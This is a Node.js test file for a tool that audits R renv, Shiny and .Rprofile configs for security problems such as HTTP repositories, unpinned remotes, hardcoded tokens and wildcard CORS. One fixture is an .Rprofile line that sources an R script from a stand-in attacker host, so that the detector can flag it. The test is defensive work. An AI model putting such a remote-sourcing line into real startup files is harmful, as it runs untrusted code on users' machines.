'use strict';
const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const {
  parseRRenvShinyConfig,
  buildAuditMarkdown,
  buildDiffMarkdown,
  buildInventoryMarkdown,
  buildInventoryCsv,
} = require('../src/rrenvshiny');
const { RRenvShinyViewModel } = require('../src/view');
const { editorHtml, csp } = require('../src/html');

const sampleLock = fs.readFileSync(path.join(__dirname, '..', 'samples', 'renv.lock'), 'utf8');
const sampleShiny = fs.readFileSync(path.join(__dirname, '..', 'samples', '_shiny.yml'), 'utf8');

describe('R, renv & Shiny Config View parser and hygiene checks', () => {
  it('parses sample renv.lock with R version, repositories and packages', () => {
    const parsed = parseRRenvShinyConfig(sampleLock, 'renv.lock');
    assert.equal(parsed.meta.format, 'renv.lock');
    assert.equal(parsed.meta.rVersion, '4.3.2');
    assert.equal(parsed.stats.repoCount, 2);
    assert.equal(parsed.stats.packageCount, 3);
    assert.ok(parsed.stats.findingErrors >= 2);
    assert.ok(parsed.stats.findingWarnings >= 1);
  });

  it('flags plaintext HTTP repo, unpinned GitHub remote and missing package hash', () => {
    const parsed = parseRRenvShinyConfig(sampleLock, 'renv.lock');
    const rules = new Set(parsed.findings.map((f) => f.rule));
    assert.ok(rules.has('renv-http-repo'));
    assert.ok(rules.has('renv-unpinned-remote'));
    assert.ok(rules.has('renv-missing-hash'));
  });

  it('parses sample _shiny.yml with debug, wildcard CORS and hardcoded token findings', () => {
    const parsed = parseRRenvShinyConfig(sampleShiny, '_shiny.yml');
    assert.equal(parsed.meta.format, 'Shiny YAML');
    const rules = new Set(parsed.findings.map((f) => f.rule));
    assert.ok(rules.has('shiny-debug-enabled'));
    assert.ok(rules.has('shiny-wildcard-cors'));
    assert.ok(rules.has('renv-hardcoded-secret'));
    assert.ok(rules.has('renv-http-repo'));
  });

  it('parses .Renviron and .Rprofile hygiene risks', () => {
    const renv = 'GITHUB_PAT=ghp_supersecret123456\nR_LIBS_USER=/Users/alice/R/libs\n';
    const pEnv = parseRRenvShinyConfig(renv, '.Renviron');
    const rEnv = new Set(pEnv.findings.map((f) => f.rule));
    assert.ok(rEnv.has('renv-hardcoded-secret'));
    assert.ok(rEnv.has('renv-hardcoded-path'));

    const rprof = 'source("http://evil.example/init.R")\noptions(warn = -1)\n';
    const pProf = parseRRenvShinyConfig(rprof, '.Rprofile');
    const rProf = new Set(pProf.findings.map((f) => f.rule));
    assert.ok(rProf.has('rprofile-remote-source'));
    assert.ok(rProf.has('rprofile-suppressed-warnings'));
  });

  it('reports zero findings on hardened renv.lock', () => {
    const clean = JSON.stringify({
      R: {
        Version: '4.4.1',
        Repositories: [{ Name: 'CRAN', URL: 'https://cloud.r-project.org' }],
      },
      Packages: {
        shiny: { Package: 'shiny', Version: '1.9.1', Source: 'Repository', Hash: 'abcdef1234567890' },
      },
    });
    const parsed = parseRRenvShinyConfig(clean, 'renv.lock');
    assert.equal(parsed.stats.findingErrors, 0);
    assert.equal(parsed.stats.findingWarnings, 0);
  });

  it('supports view model filtering, pagination and detail lookup', () => {
    const parsed = parseRRenvShinyConfig(sampleLock, 'renv.lock');
    const vm = new RRenvShinyViewModel(parsed, 'renv.lock', sampleLock.length);
    assert.equal(vm.totalCount(), parsed.rows.length);
    const fCount = vm.setFilter({ kind: 'findings' });
    assert.ok(fCount > 0 && fCount < vm.totalCount());
    const tCount = vm.setFilter({ text: 'ggplot2' });
    assert.equal(tCount, 1);
    const d = vm.detail(0);
    assert.ok(d && d.name);
  });

  it('generates audit, diff, inventory markdown and csv reports', () => {
    const p1 = parseRRenvShinyConfig(sampleLock, 'renv.lock');
    const p2 = parseRRenvShinyConfig(sampleShiny, '_shiny.yml');
    const audit = buildAuditMarkdown([{ fileName: 'renv.lock', parsed: p1 }]);
    assert.match(audit, /R, renv & Shiny Config Hygiene Audit/);
    assert.match(audit, /renv-unpinned-remote/);
    const diff = buildDiffMarkdown('renv.lock', p1, '_shiny.yml', p2);
    assert.match(diff, /R & renv Config Diff/);
    const invMd = buildInventoryMarkdown(p1, 'renv.lock');
    assert.match(invMd, /R & renv Config Inventory/);
    const invCsv = buildInventoryCsv(p1);
    assert.match(invCsv, /^name,scope,kind,value,security,risk,line/m);
  });

  it('builds strict CSP editor HTML', () => {
    const html = editorHtml({ cspSource: 'vscode-webview://x', script: 'a.js', styleUri: 'a.css', title: 'renv.lock', nonce: 'abc123' });
    assert.match(html, /default-src 'none'/);
    assert.match(html, /script-src 'nonce-abc123'/);
    assert.match(csp('vscode-webview://x', 'n1'), /style-src vscode-webview:\/\/x 'nonce-n1'/);
  });
});
